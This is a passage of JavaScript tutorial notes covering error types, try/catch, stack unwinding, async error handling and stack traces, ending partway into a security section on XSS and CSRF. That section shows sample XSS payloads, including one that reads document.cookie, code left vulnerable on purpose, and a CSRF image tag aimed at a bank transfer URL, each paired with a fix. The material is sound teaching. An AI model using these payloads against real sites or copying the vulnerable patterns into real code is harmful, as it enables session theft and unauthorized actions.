isLittleEndian(); // true on most modern CPUs
```

---

## **22. Summary Table**

| Feature                       | Description                                                |
| ----------------------------- | ---------------------------------------------------------- |
| **Purpose**                   | Fine-grained read/write on ArrayBuffer                     |
| **Key Control**               | Byte offset + Endianness                                   |
| **Supports Mixed Data Types** | Yes                                                        |
| **Performance**               | Slower than TypedArray                                     |
| **Endianness Param**          | Boolean (true = little, false = big)                       |
| **BigInt Support**            | Yes (64-bit)                                               |
| **Common Uses**               | Binary parsing, protocol decoding, structure serialization |

---

## **23. One-Line Summary**

> **DataView = raw, byte-level power.**
> When TypedArrays are too rigid, DataView gives you full binary control — byte offsets, type flexibility, and portable endianness handling.




---

# **Error Types & Error Handling**

---

## **1️⃣ What Is an Error in JavaScript?**

An **Error** is a built-in object representing something wrong at runtime or compile time.
Every error is an **instance of `Error`**, or one of its subclasses.

They are not just messages — they carry a **stack trace**, **type**, and **metadata**.

---

## **2️⃣ Built-in Error Hierarchy**

All error types inherit from the **Error** constructor.

```
Error
├── EvalError
├── RangeError
├── ReferenceError
├── SyntaxError
├── TypeError
├── URIError
└── AggregateError (ES2021)
```

---

## **3️⃣ Common Error Types (with Examples)**

### **1. Error**

The base type — you rarely throw it directly unless for custom cases.

```js
throw new Error("Something went wrong");
```

---

### **2. ReferenceError**

Occurs when you reference a variable that doesn’t exist or is in TDZ.

```js
console.log(x); // ❌ ReferenceError
let x = 10;
```

Also happens when accessing undeclared globals or bad scope references.

---

### **3. TypeError**

Wrong data type or invalid operation on a value.

```js
let num = 10;
num.toUpperCase(); // ❌ TypeError
null.f();          // ❌ TypeError
```

Also triggered when trying to call non-functions or mutate `const`.

---

### **4. SyntaxError**

Code cannot be parsed — detected at compile (parse) time, before execution.

```js
eval("let a = ;"); // ❌ SyntaxError
```

✅ You can only catch it if it occurs **inside eval** or dynamically parsed code.

---

### **5. RangeError**

Value not in an allowed range.

```js
new Array(-1);   // ❌ RangeError
Number.toFixed(100); // ❌ RangeError
```

✅ Happens with invalid array length, recursion limit, etc.

---

### **6. URIError**

Invalid use of `encodeURI` or `decodeURI`.

```js
decodeURI("%"); // ❌ URIError
```

---

### **7. EvalError**

Used to be for `eval()` misuse, but almost obsolete now.
It’s still part of the spec for compatibility.

---

### **8. AggregateError (ES2021+)**

Thrown when multiple errors occur in a single operation — typically in `Promise.any()` or `Promise.allSettled()`.

```js
Promise.any([
  Promise.reject("A"),
  Promise.reject("B"),
])
.catch(err => console.log(err.errors)); // ["A", "B"]
```

✅ Contains an `.errors` array with all underlying failures.

---

## **4️⃣ Custom Errors**

You can define your own with proper inheritance.

```js
class ValidationError extends Error {
  constructor(message) {
    super(message);
    this.name = "ValidationError";
  }
}

throw new ValidationError("Invalid email");
```

✅ Always call `super(message)` so the `message` and `stack` are initialized properly.

---

## **5️⃣ How `try...catch...finally` Works**

### **Syntax**

```js
try {
  // code that may throw
} catch (err) {
  // handle error
} finally {
  // always runs
}
```

### **Execution Flow**

| Step | Action                                                         |
| ---- | -------------------------------------------------------------- |
| 1    | Execute code inside `try`                                      |
| 2    | If no error → skip `catch`, run `finally`                      |
| 3    | If error → jump to `catch`                                     |
| 4    | Run `finally` afterward in both cases                          |
| 5    | If `finally` has a return, it overrides earlier returns/errors |

---

### **Example**

```js
function test() {
  try {
    console.log("start");
    throw new Error("oops");
  } catch (e) {
    console.log("caught", e.message);
  } finally {
    console.log("cleanup");
  }
}
test();
```

✅ Output:

```
start
caught oops
cleanup
```

---

### ⚠️ **Finally Overrides Return**

```js
function f() {
  try {
    return 1;
  } finally {
    return 2;
  }
}
console.log(f()); // 2
```

✅ Whatever is returned in `finally` wins.

---

## **6️⃣ Error Propagation**

If an error isn’t caught, it bubbles up the call stack.

```js
function c() { throw new Error("boom"); }
function b() { c(); }
function a() { b(); }
a(); // Uncaught Error: boom
```

✅ If no `try/catch` in any function — it crashes at the top (global error).

---

### **Catching in the Chain**

```js
function c() { throw new Error("boom"); }
function b() { c(); }
function a() {
  try {
    b();
  } catch (e) {
    console.log("caught:", e.message);
  }
}
a(); // caught: boom
```

✅ Error travels up until caught.

---

## **7️⃣ Asynchronous Error Handling**

### ❌ WRONG:

```js
try {
  setTimeout(() => {
    throw new Error("async fail");
  }, 1000);
} catch (e) {
  console.log("won't catch this");
}
```

✅ The `try` block exits before the async callback runs → can’t catch async errors that way.

---

### ✅ RIGHT (inside callback)

```js
setTimeout(() => {
  try {
    throw new Error("async fail");
  } catch (e) {
    console.log("caught async", e.message);
  }
}, 1000);
```

---

### **With Promises**

You handle errors with `.catch()` or `try/await`.

```js
Promise.reject("fail").catch(e => console.log(e));
```

or with async/await:

```js
async function run() {
  try {
    await Promise.reject("boom");
  } catch (e) {
    console.log("caught:", e);
  }
}
run();
```

---

### ⚠️ Unhandled Rejections

If a Promise rejects and isn’t caught → `unhandledrejection` event triggers.

```js
window.addEventListener("unhandledrejection", e => {
  console.error("Unhandled:", e.reason);
});
```

---

## **8️⃣ Throwing Custom Data**

You can throw **any type** — but best practice is to always throw `Error` objects.

```js
throw "string";          // ❌ bad
throw { msg: "oops" };   // ❌ bad
throw new Error("Oops"); // ✅ correct
```

✅ Only `Error` objects give proper stack traces and `name` properties.

---

## **9️⃣ `Error` Object Properties**

| Property  | Description                              |
| --------- | ---------------------------------------- |
| `name`    | Error type (e.g. “TypeError”)            |
| `message` | Human-readable description               |
| `stack`   | String with call stack (engine-specific) |
| `cause`   | Optional, error chaining (ES2022+)       |

Example:

```js
try {
  throw new Error("failed", { cause: "timeout" });
} catch (e) {
  console.log(e.name, e.message, e.cause);
}
```

✅ Output:

```
Error failed timeout
```

---

## **🔟 Error Chaining with `cause`**

```js
function processData() {
  try {
    JSON.parse("{bad}");
  } catch (err) {
    throw new Error("Invalid JSON", { cause: err });
  }
}

try {
  processData();
} catch (e) {
  console.error(e.message);
  console.error("Cause:", e.cause.message);
}
```

✅ Output:

```
Invalid JSON
Cause: Unexpected token b in JSON
```

---

## **11️⃣ Defensive Error Handling Pattern**

```js
function safe(fn) {
  try {
    return fn();
  } catch (e) {
    console.error("Error:", e.message);
    return null;
  }
}

const result = safe(() => JSON.parse("{bad}"));
console.log(result); // null
```

✅ Encapsulates risky code and avoids crashes.

---

## **12️⃣ Async Safe Pattern**

Wrap async operations safely.

```js
async function safeAsync(promise) {
  try {
    return [await promise, null];
  } catch (e) {
    return [null, e];
  }
}

const [data, err] = await safeAsync(fetch("bad-url"));
if (err) console.error(err.message);
```

✅ Cleaner async handling without nested try/catch.

---

## **13️⃣ Global Error Events**

In browsers:

```js
window.addEventListener("error", e => {
  console.error("Global Error:", e.message);
});
```

In Node.js:

```js
process.on("uncaughtException", err => {
  console.error("Uncaught:", err);
});
```

✅ Use these only for logging — not recovery.

---

## **14️⃣ Throw Inside `catch`**

Re-throwing errors allows propagation up the chain.

```js
try {
  JSON.parse("{bad}");
} catch (e) {
  console.error("Caught:", e.message);
  throw e; // rethrow for upper handler
}
```

---

## **15️⃣ Nested Try/Catch**

Inner `try` can handle specific logic, outer handles fallback.

```js
try {
  try {
    throw new Error("minor");
  } catch (e) {
    console.log("inner caught:", e.message);
    throw new Error("major");
  }
} catch (e) {
  console.log("outer caught:", e.message);
}
```

✅ Output:

```
inner caught: minor
outer caught: major
```

---

## **16️⃣ Error Handling Flow Diagram**

```
       ┌────────────────────────────┐
       │     try { code }           │
       └───────────┬────────────────┘
                   │
         Error? ───┴──► yes ─► catch(err)
                   │
                   ▼
               finally()
                   │
                   ▼
            resume normal flow
```

---

## **17️⃣ Common Interview Questions**

| Question                                       | Answer                                                                          |
| ---------------------------------------------- | ------------------------------------------------------------------------------- |
| What happens if you throw a string?            | It works, but bad practice — no stack trace.                                    |
| Can `finally` override return?                 | Yes.                                                                            |
| Does `catch` handle async errors?              | No, unless awaited.                                                             |
| When is `SyntaxError` thrown?                  | At parse time.                                                                  |
| How to handle Promise rejections globally?     | `unhandledrejection` event.                                                     |
| Difference between ReferenceError & TypeError? | Reference = variable doesn’t exist; Type = invalid operation on valid variable. |
| Can you catch eval() SyntaxError?              | Only inside eval, not globally.                                                 |
| What’s AggregateError?                         | Groups multiple errors (Promise.any).                                           |
| Are classes strict by default?                 | Yes — all modern JS runs in strict mode.                                        |
| Can `throw` be used outside try/catch?         | Yes, but it crashes the program.                                                |

---

## **18️⃣ Best Practices**

✅ Always throw `Error` objects, not primitives.
✅ Use specific error types (`TypeError`, `RangeError`, etc.).
✅ Always log stack traces when debugging.
✅ Use `finally` for cleanup (closing files, removing listeners).
✅ Don’t swallow errors silently (empty catch).
✅ For async code, use `try/await` or `.catch()`.
✅ Implement global error logging in production (Sentry, etc.).

---

## **19️⃣ Summary Table**

| Type               | When Happens               | Example             |
| ------------------ | -------------------------- | ------------------- |
| **Error**          | Generic                    | `throw new Error()` |
| **ReferenceError** | Access undeclared variable | `x` before declare  |
| **TypeError**      | Invalid type operation     | `null.f()`          |
| **SyntaxError**    | Invalid code               | `eval("let a = ;")` |
| **RangeError**     | Out-of-range               | `new Array(-1)`     |
| **URIError**       | Malformed URI              | `decodeURI("%")`    |
| **AggregateError** | Multiple promise errors    | `Promise.any()`     |

---

## **20️⃣ Interview-Ready Definition**

> “JavaScript errors are runtime exceptions derived from the `Error` object.
> Common types include ReferenceError, TypeError, SyntaxError, RangeError, URIError, and AggregateError.
> Use `try...catch...finally` for synchronous handling, and `.catch()` or `try/await` for asynchronous ones.
> Errors propagate up the call stack until caught, and `finally` always executes regardless of the outcome.”

---



---

# **Error Mechanics — Call Stack, Propagation & Async Queues**

---

## **1️⃣ Call Stack Before & After an Error**

Every function call creates an **Execution Context** pushed onto the **Call Stack**.
When an error occurs:

* JS immediately **stops execution in the current frame**
* Begins **unwinding (popping)** frames upward
  until it finds a `try...catch`.

---

### **Example**

```js
function third() {
  throw new Error("Boom!");
}
function second() {
  third();
}
function first() {
  second();
}
first();
```

---

### **Step-by-Step Stack Timeline**

#### **Before Error**

```
┌──────────────────────────┐
│ third()  ← running here  │
│ second()                 │
│ first()                  │
│ global()                 │
└──────────────────────────┘
```

When `third()` executes `throw new Error("Boom!")`
→ the engine **stops current execution immediately**.

---

#### **Unwinding Process**

1. `third()` is removed (since it threw)
2. Control passes back to `second()`
3. `second()` has no `try/catch` → pop it
4. `first()` also doesn’t handle → pop it
5. Reaches global — still uncaught
   → runtime throws **Uncaught Error: Boom!**

---

#### **After Unhandled Error**

```
┌──────────────────────────┐
│   (empty call stack)     │
└──────────────────────────┘
⮑ Program terminated
⮑ Error printed with stack trace
```

---

## **2️⃣ Error Propagation Flow (Stack Unwinding)**

### **Core Rule**

> If an error occurs inside a function, the JS engine **walks up the call stack** until it finds a `catch` block.
> If none is found, the program crashes (global error).

---

### **Example**

```js
function A() {
  B();
}
function B() {
  C();
}
function C() {
  throw new Error("Failure");
}

try {
  A();
} catch (err) {
  console.log("Caught:", err.message);
}
```

---

### **Flow Diagram**

```
[Global Context]
      │
      ▼
     A() ───────► [push A to stack]
      │
      ▼
     B() ───────► [push B]
      │
      ▼
     C() ───────► [push C]
      │
      ▼
 throw Error ───► [pop C] 
                   │
                   ▼
                [back to B]
                   │
                   ▼
                [no catch] → pop B
                   │
                   ▼
                [back to A]
                   │
                   ▼
                [no catch] → pop A
                   │
                   ▼
                [Global]
                   │
                   ▼
             try...catch found ✅
```

✅ Output: `Caught: Failure`

---

### **If No try/catch Exists**

```
Uncaught Error: Failure
    at C (...)
    at B (...)
    at A (...)
    at global (...)
```

---

## **3️⃣ Stack Snapshot Before & After Try/Catch**

### **Before Error**

```
┌──────────────────────────────┐
│ C() executing → throws error │
│ B()                          │
│ A()                          │
│ Global                       │
└──────────────────────────────┘
```

### **After Catch**

```
┌──────────────────────────────┐
│ Global context executing     │
│ Catch block running ✅        │
└──────────────────────────────┘
```

All intermediate frames (`A`, `B`, `C`) are destroyed during unwinding.

---

## **4️⃣ Error Inside Catch or Finally**

If another error happens inside `catch`,
that new one starts a **new propagation chain**.

```js
try {
  throw new Error("Main");
} catch (e) {
  console.log("Caught:", e.message);
  throw new Error("Secondary");
}
```

✅ The second throw creates **a fresh stack trace**, starting from inside `catch`.

---

### **Finally Behavior**

`finally` always runs — even if you throw inside `try` or `catch`.

```js
try {
  throw new Error("oops");
} catch (e) {
  console.log("caught");
} finally {
  console.log("cleanup");
}
```

✅ Output:

```
caught
cleanup
```

If `finally` itself throws — that new error **replaces** the old one.

---

## **5️⃣ Asynchronous Error Handling — The Real Difference**

JS separates async errors into different **task queues**.
They do **not** propagate through the synchronous call stack.

---

### **Example: Async Callback**

```js
try {
  setTimeout(() => {
    throw new Error("Async fail");
  }, 0);
} catch (e) {
  console.log("Won’t catch this");
}
```

#### **Timeline**

1. `setTimeout()` schedules a task (macrotask)
2. `try` block completes and exits
3. Later, callback runs in a **new call stack**
4. No surrounding `try` anymore → Uncaught async error

✅ The error occurs **in a future event loop tick**,
not in the original synchronous stack.

---

### **Visualization**

#### **Synchronous Error**

```
Global → FunctionA → FunctionB → throw → catch ✅ (same stack)
```

#### **Asynchronous Error**

```
Global → setTimeout()
⤷ Schedules callback
⤷ Global stack finishes
Later:
New stack → callback throws ❌ (no parent stack)
```

---

### **Fix: Catch Inside Async Context**

```js
setTimeout(() => {
  try {
    throw new Error("Handled async");
  } catch (e) {
    console.log("Caught async:", e.message);
  }
});
```

✅ Works — because `try/catch` is in the same async callback’s stack.

---

## **6️⃣ Promises: Microtask Error Queue**

Promises create their own **microtask queue** —
errors are handled differently.

---

### **Example**

```js
Promise.reject("Boom")
  .catch(e => console.log("Caught:", e));
```

✅ Promise rejections don’t crash immediately —
they’re stored in the **Promise Job Queue** until the `.catch()` handles them.

---

### **If You Forget `.catch()`**

```js
Promise.reject("Boom!");
```

The engine schedules it as an **unhandledrejection** event later.

✅ Example (browser):

```js
window.addEventListener("unhandledrejection", e => {
  console.error("Unhandled:", e.reason);
});
```

---

### **Async/Await Is Syntactic Sugar**

```js
async function run() {
  throw new Error("fail");
}

run(); // ❌ UnhandledPromiseRejection
```

✅ Equivalent to:

```js
Promise.reject(new Error("fail"));
```

Catch it properly:

```js
run().catch(e => console.log("Caught:", e.message));
```

or via try/await:

```js
async function run() {
  try {
    throw new Error("fail");
  } catch (e) {
    console.log("Caught:", e.message);
  }
}
run();
```

---

## **7️⃣ Visual: Sync vs Async Error Flow**

```
             ┌─────────────────────────────┐
             │        Sync Error           │
             │ (same call stack unwinds)   │
             │ try → throw → catch → done  │
             └─────────────────────────────┘
                          │
                          ▼
             ┌─────────────────────────────┐
             │        Async Error          │
             │ (new call stack created)    │
             │ try exits early             │
             │ later task throws           │
             │ must catch in callback/.catch│
             └─────────────────────────────┘
```

---

## **8️⃣ Error Propagation Through Promises**

### **Chain Example**

```js
Promise.resolve()
  .then(() => { throw new Error("Fail A"); })
  .catch(err => {
    console.log("Caught A");
    throw new Error("Fail B");
  })
  .catch(err => console.log("Caught B"));
```

✅ Output:

```
Caught A
Caught B
```

Because each `.catch` handles previous promise’s rejection
and creates a **new resolved/rejected** promise downstream.

---

### **Chained Flow Visualization**

```
[Promise 1]
   ↓ throw
[Promise 2] (rejected)
   ↓ .catch() handles
[Promise 3]
   ↓ throw again
[Promise 4] → final .catch()
```

✅ Each `.then` / `.catch` creates a new Promise, not the same one.

---

## **9️⃣ Full Engine Flow Summary**

### **Synchronous Error:**

```
Call stack builds → throw → stack unwinds → catch → resume
```

### **Asynchronous Error (Timers, I/O):**

```
Call stack builds → async API schedules task → stack clears
Later:
→ new stack runs → throw → uncaught unless caught there
```

### **Promise Error:**

```
Microtask scheduled → reject → wait for .catch() → if missing → unhandledrejection event
```

---

## **🔟 Diagram: Stack States Before/After**

```
BEFORE ERROR
┌──────────────┐
│ runTask()    │
│ helper()     │
│ riskyOp() ⚠️ │
│ global()     │
└──────────────┘

AFTER ERROR (if unhandled)
┌──────────────┐
│ global()     │
└──────────────┘
❌ Uncaught Error displayed
```

✅ **Each stack frame is destroyed** as it’s unwound.

---

## **11️⃣ Global Error Catchers**

| Environment | Event                              | Purpose              |
| ----------- | ---------------------------------- | -------------------- |
| Browser     | `window.onerror`                   | Uncaught sync errors |
| Browser     | `window.onunhandledrejection`      | Promise rejections   |
| Node.js     | `process.on('uncaughtException')`  | Uncaught sync        |
| Node.js     | `process.on('unhandledRejection')` | Uncaught Promise     |

✅ Useful for global logging — never for recovery logic.

---

## **12️⃣ Real-World Strategy**

| Type               | Correct Handling                 |
| ------------------ | -------------------------------- |
| Synchronous        | `try/catch/finally`              |
| Async callback     | Catch inside callback            |
| Promise            | `.catch()` or `try/await`        |
| Multiple async ops | `Promise.allSettled()`           |
| Unhandled global   | Global handler for logging       |
| Production         | Use tools like Sentry or Bugsnag |

---

## **13️⃣ Interview-Level Summary**

> “When an error occurs, the call stack immediately stops and unwinds until it finds a matching `catch`.
> Each frame is destroyed during unwinding.
> Asynchronous callbacks run in new stacks, so `try/catch` around them won’t work.
> Promise rejections go into a microtask queue and are handled by `.catch()` or `try/await`.
> Unhandled ones trigger `unhandledrejection` events.”

---

## **14️⃣ Mnemonic**

```
S Y N C  → Same stack
A S Y N C → Separate stack
P R O M I S E → Microtask stack
```

---

# ⚙️ **Error Stacks & Tracing in JavaScript — The Full Internal Deep Dive**

Errors in JavaScript are more than just red text — they carry a *runtime breadcrumb trail* that tells you **where** and **how** the code failed.
Understanding **Error stacks**, **tracing**, and **debug flow** is critical for debugging, performance profiling, and production-grade logging systems.

Let’s break it all down — from the `Error` object internals to stack trace formats, async gaps, Node vs Browser differences, and custom tracing setups.

---

## 🧩 1. What Is an Error Object?

An **Error object** represents a runtime exception in JavaScript.
Every time JS encounters something unexpected — or you explicitly throw — an `Error` instance is created.

```js
const err = new Error("Something went wrong")
console.log(err.name)    // "Error"
console.log(err.message) // "Something went wrong"
```

### 🔹 Default Properties

| Property           | Description                                                     |
| ------------------ | --------------------------------------------------------------- |
| `name`             | Error type (e.g., `"Error"`, `"TypeError"`, `"ReferenceError"`) |
| `message`          | Human-readable reason                                           |
| `stack`            | The call stack at the moment of error creation                  |
| `cause` *(ES2022)* | Optional nested cause                                           |

---

## ⚙️ 2. The Stack Trace

A **stack trace** is the **execution path** leading to the error — it lists each function call, file, and line that led to the failure.

Example:

```js
function a() { b() }
function b() { c() }
function c() { throw new Error("Crashed!") }
a()
```

Output:

```
Error: Crashed!
    at c (index.js:3:15)
    at b (index.js:2:15)
    at a (index.js:1:15)
    at index.js:4:1
```

### 🔹 Interpretation

* Top frame → where the error **originated**
* Bottom frames → how it **was called**

Each line includes:

```
at <function> (<file>:<line>:<column>)
```

---

## ⚙️ 3. Stack Capture Timing — Important Detail

The `stack` property is captured when the `Error` object is **created**, not when it’s **thrown**.

```js
const err = new Error("Test")
setTimeout(() => { throw err }, 1000)
```

Stack trace points to where `new Error()` happened, **not** where it was thrown.

✅ **Best Practice:**
Always `new Error()` **as close to throw site as possible.**

---

## ⚙️ 4. Built-in Error Types (and What They Mean)

| Error Type       | Trigger                                                      |
| ---------------- | ------------------------------------------------------------ |
| `Error`          | Generic base error                                           |
| `ReferenceError` | Accessing an undeclared variable                             |
| `TypeError`      | Invalid operation on a value (`undefined is not a function`) |
| `RangeError`     | Out-of-range value (`new Array(-1)`)                         |
| `SyntaxError`    | Invalid code syntax (caught at parse time)                   |
| `URIError`       | Bad URI functions (`decodeURI('%')`)                         |
| `EvalError`      | `eval()` misuse (rare)                                       |
| `AggregateError` | Group of multiple errors (Promise.any)                       |

---

## ⚙️ 5. Custom Errors

```js
class ValidationError extends Error {
  constructor(message, cause) {
    super(message, { cause })
    this.name = "ValidationError"
  }
}

throw new ValidationError("Invalid email", new TypeError("Expected string"))
```

✅ The `cause` property links chained errors:

```js
err.cause // TypeError: Expected string
```

---

## ⚙️ 6. Stack Format Differences — Browser vs Node

| Feature           | Browser                            | Node.js                    |
| ----------------- | ---------------------------------- | -------------------------- |
| Stack property    | Non-standard, but widely supported | Fully supported            |
| Format            | “at function (file:line:col)”      | Same (V8 style)            |
| Access            | `error.stack`                      | `error.stack`              |
| Frame depth limit | ~10                                | ~10,000                    |
| Source maps       | Used by DevTools                   | Used by source-map-support |

### Browser Example:

```
TypeError: Cannot read properties of undefined
    at greet (main.js:4:12)
    at main.js:8:1
```

### Node Example:

```
TypeError: Cannot read properties of undefined
    at greet (/home/app/main.js:4:12)
    at Object.<anonymous> (/home/app/main.js:8:1)
```

---

## ⚙️ 7. Stack Trace Elements

Each stack frame includes:

* **Function name**
* **File name**
* **Line & column**
* Sometimes **async origin marker**

Example (Node async stack):

```
at async processUser (service.js:21:5)
at async run (/home/index.js:10:3)
```

---

## ⚙️ 8. Stack Depth & Recursion

Too deep recursion → stack overflow.

```js
function recurse() {
  recurse()
}
recurse() // RangeError: Maximum call stack size exceeded
```

Each recursive call pushes a new frame.
**No Tail Call Optimization (TCO)** in Node/Chrome, so every call consumes stack.

---

## ⚙️ 9. Capturing the Stack Without Throwing

You can capture stack traces for diagnostics without actually throwing errors:

```js
const err = new Error("Stack trace capture")
console.log(err.stack)
```

Or explicitly via:

```js
Error.captureStackTrace(err)
```

(Node.js-only method)

---

## ⚙️ 10. `Error.captureStackTrace` (Node Exclusive)

```js
function customError() {
  const err = {}
  Error.captureStackTrace(err)
  return err
}

console.log(customError().stack)
```

* Skips function itself from trace.
* Used internally in Node for cleaner error stacks.

You can pass a **constructor reference** to define the “stack root”:

```js
function MyError() {
  Error.captureStackTrace(this, MyError)
}
```

---

## ⚙️ 11. Error Stack in Async Code

Async functions split stack traces —
because each `await` creates a new microtask (event loop boundary).

```js
async function a() { await b() }
async function b() { throw new Error("Boom") }
a()
```

Output:

```
Error: Boom
    at b (index.js:2:9)
    at async a (index.js:1:21)
```

Notice: async stack stitching works in modern V8 engines.
Older Node versions lost context across async boundaries.

---

## ⚙️ 12. Chained Causes (ES2022)

You can attach “causal” context to errors for better stack tracing:

```js
try {
  JSON.parse(undefined)
} catch (err) {
  throw new Error("Failed to parse config", { cause: err })
}
```

Output:

```
Error: Failed to parse config
    at ...
Caused by: SyntaxError: Unexpected token u in JSON
```

✅ Supported in Node 16+ and modern browsers.

---

## ⚙️ 13. Source Maps & Stack Mapping (Frontend)

Transpiled JS (Babel, TypeScript, Webpack) changes line numbers.
Source maps reverse-map error positions back to your original source.

Browser DevTools automatically use `.map` files:

```
main.js → main.ts (line 42)
```

In Node:

```bash
npm i source-map-support
```

Then:

```js
require('source-map-support').install()
```

---

## ⚙️ 14. Stack Trace Limits

Control max trace depth:

```js
Error.stackTraceLimit = 50
```

Default:

* Node: ~10
* Chrome: ~10
* Safari: variable

Increasing it helps for recursive functions but impacts performance.

---

## ⚙️ 15. Error Boundaries in Async Contexts

### In Promises:

```js
Promise.reject(new Error("Fail")).catch(console.error)
```

Without `.catch()`, unhandled rejections trigger global handlers.

### Node:

```js
process.on("unhandledRejection", err => console.error("Unhandled:", err))
process.on("uncaughtException", err => console.error("Fatal:", err))
```

### Browser:

```js
window.addEventListener("unhandledrejection", e => console.log(e.reason))
window.addEventListener("error", e => console.log(e.error))
```

---

## ⚙️ 16. Error Stack Sanitization (Security)

Don’t expose full stacks in production APIs —
they often reveal file paths, source structure, or environment variables.

Example:

```json
{
  "error": "Internal Server Error",
  "details": "stack removed for security"
}
```

---

## ⚙️ 17. Error Logging Best Practices

✅ Always log:

* `name`
* `message`
* `stack`
* Optional `cause`

```js
try {
  doTask()
} catch (e) {
  console.error(`[${e.name}] ${e.message}\n${e.stack}`)
}
```

✅ Structured logging:

```js
console.error(JSON.stringify({
  type: e.name,
  msg: e.message,
  stack: e.stack.split("\n")
}))
```

---

## ⚙️ 18. Async Stack Stitching (V8 Internals)

Modern V8 supports **async stack traces**, preserving context across awaits:

```js
async function one() { await two() }
async function two() { await three() }
async function three() { throw new Error("Async crash") }
one()
```

Trace includes all async function names — previously it stopped at the first await.

```
Error: Async crash
    at three
    at async two
    at async one
```

✅ Modern Node and Chrome support full async call chain preservation.

---

## ⚙️ 19. Error Stack Customization

You can override the stack message manually:

```js
const err = new Error("Manual Stack")
err.stack = "Custom stack info"
throw err
```

But avoid this in production — you lose debugging metadata.

---

## ⚙️ 20. Real-World Example — Tracing an API Failure

```js
async function fetchUser(id) {
  try {
    const res = await fetch(`/api/user/${id}`)
    if (!res.ok) throw new Error(`Bad response: ${res.status}`)
    return await res.json()
  } catch (err) {
    throw new Error(`Failed to fetch user ${id}`, { cause: err })
  }
}

fetchUser(99).catch(console.error)
```

Trace shows both levels:

```
Error: Failed to fetch user 99
Caused by: Error: Bad response: 404
```

---

## ⚙️ 21. Rapid Fire (Interview Mode)

| Question                                                    | Answer                                    |
| ----------------------------------------------------------- | ----------------------------------------- |
| What’s `error.stack`?                                       | Call trace showing where error originated |
| When is stack captured?                                     | On `new Error()`, not `throw`             |
| Does JS have structured stack frames?                       | Yes, as strings (V8 format)               |
| Difference between `throw new Error()` and `throw "error"`? | Only Error gives stack                    |
| Can async errors show full call chain?                      | Yes (modern V8)                           |
| What’s `Error.captureStackTrace()`?                         | Node API for manual stack capture         |
| How to link nested errors?                                  | Use `{ cause }`                           |
| What is `Error.stackTraceLimit`?                            | Limits how many frames appear             |
| Are stack traces standardized?                              | Mostly V8-style, not fully ECMAScript     |
| Should you expose stacks to clients?                        | No — sanitize in prod logs                |

---

## ⚙️ 22. Summary Table

| Concept                   | Browser          | Node                              |
| ------------------------- | ---------------- | --------------------------------- |
| `error.stack`             | ✅ Supported      | ✅ Supported                       |
| Stack capture timing      | On creation      | On creation                       |
| `Error.captureStackTrace` | ❌                | ✅                                 |
| `cause` property          | ✅ (modern)       | ✅                                 |
| Source maps               | ✅ via DevTools   | ✅ via `source-map-support`        |
| Async stack preservation  | ✅ (V8+)          | ✅                                 |
| Default limit             | 10               | 10                                |
| Global error handler      | `window.onerror` | `process.on('uncaughtException')` |

---

# ⚡ Final Takeaway

✅ **`error.stack` = call history snapshot at creation time.**
✅ **Trace = breadcrumb trail of function calls to failure.**
✅ **Async stack stitching** now preserves awaits in modern JS.
✅ **Node has advanced control (`Error.captureStackTrace`).**
✅ Always **log structured errors**, not raw strings.
✅ Never expose full stacks in production responses.

---

**Rule of Thumb:**

> “The `stack` tells you *how* it broke.
> The `cause` tells you *why* it broke.”

---


# **JavaScript Security: XSS, CSRF, and Eval Dangers**

---

## **1. Core Concept: Why Security Matters in JS**

JavaScript runs **on the client side**, inside the user’s browser. That means **malicious input or script injection** can directly execute within a trusted environment — your app.
Attackers exploit this to **steal cookies, tokens, user data, or perform unauthorized actions**.

Three major threats to understand deeply:

1. **XSS (Cross-Site Scripting)**
2. **CSRF (Cross-Site Request Forgery)**
3. **Eval & Dynamic Code Execution Dangers**

---

## **2. XSS (Cross-Site Scripting)**

### **Definition**

XSS happens when **malicious scripts** are injected into web pages viewed by other users.
The browser executes that malicious JavaScript because it trusts the site.

> In simple terms: Attacker runs their script in your users’ browsers.

---

### **Types of XSS**

#### **1. Stored XSS (Persistent)**

Malicious code is **stored** on the server (DB, comment, profile bio, etc.) and sent to users later.

**Example:**

```html
<!-- Attacker submits -->
<script>alert('Hacked')</script>

<!-- Later displayed on another user's page -->
<div>Hi! <script>alert('Hacked')</script></div>
```

➡ Every user viewing that page triggers the script.

---

#### **2. Reflected XSS**

Malicious code comes **via URL or request**, reflected immediately in the response.

**Example:**

```
https://example.com/search?q=<script>alert('Hacked')</script>
```

```js
res.send(`<h1>Results for ${req.query.q}</h1>`);
```

The injected `<script>` executes when page renders.

---

#### **3. DOM-Based XSS**

Attack occurs **entirely in the browser**, manipulating the DOM without server involvement.

**Example:**

```js
// Vulnerable client-side code
document.body.innerHTML = location.hash.substring(1);
```

If user visits:

```
https://example.com/#<img src=x onerror=alert('XSS')>
```

The script executes immediately.

---

### **Impact of XSS**

* Cookie/session theft
* Account takeover
* Keylogging
* Redirect to phishing page
* Defacing or data exfiltration

---

### **Prevention**

#### **1. Escape Output**

Never directly insert user input into HTML.
Use **proper escaping** or **templating** libraries.

**Bad:**

```js
element.innerHTML = userInput;
```

**Good:**

```js
element.textContent = userInput;
```

---

#### **2. Content Security Policy (CSP)**

Add an HTTP header:

```
Content-Security-Policy: default-src 'self'; script-src 'self'
```

Restricts where scripts can load from and disallows inline scripts.

---

#### **3. Sanitize Input**

Use libraries like **DOMPurify**:

```js
const clean = DOMPurify.sanitize(userInput);
div.innerHTML = clean;
```

---

#### **4. Use HTTPOnly Cookies**

Prevents JavaScript access to cookies:

```
Set-Cookie: session=abc123; HttpOnly
```

---

#### **5. Avoid `innerHTML`, `document.write()`, `dangerouslySetInnerHTML`**

These are classic XSS vectors in JS and React.

---

### **Real Example**

**Attack:**

```html
<input value="<img src=x onerror=alert(document.cookie)>">
```

**Result:**
Cookies stolen → attacker logs in as you.

---

## **3. CSRF (Cross-Site Request Forgery)**

### **Definition**

CSRF tricks a **logged-in user** into performing an unwanted action on a website where they’re authenticated.

> Example: Attacker forces user to transfer money without their knowledge.

---

### **How It Works**

1. User logs into `bank.com` (session cookie stored).
2. Attacker sends malicious link or embeds a form on another site:

   ```html
   <img src="https://bank.com/transfer?to=hacker&amount=10000">
   ```
3. Browser automatically includes session cookies.
4. Server sees a valid session → processes transfer.

User never clicked “Transfer” on purpose.

---

### **Impact**

* Unauthorized fund transfers
* Changing email/password
* Posting as someone else
* Deleting or modifying user data

---

### **Prevention Techniques**

#### **1. CSRF Tokens**

Each request (form or AJAX) includes a unique, unpredictable token that the server validates.

**Server:**

```js
res.render('form', { csrfToken: generateToken(req.session.id) });
```

**Client:**

```html
<form method="POST">
  <input type="hidden" name="csrfToken" value="unique123">
</form>
```

**Server Validation:**

```js
if (req.body.csrfToken !== expectedToken) reject();
```

---

#### **2. SameSite Cookies**

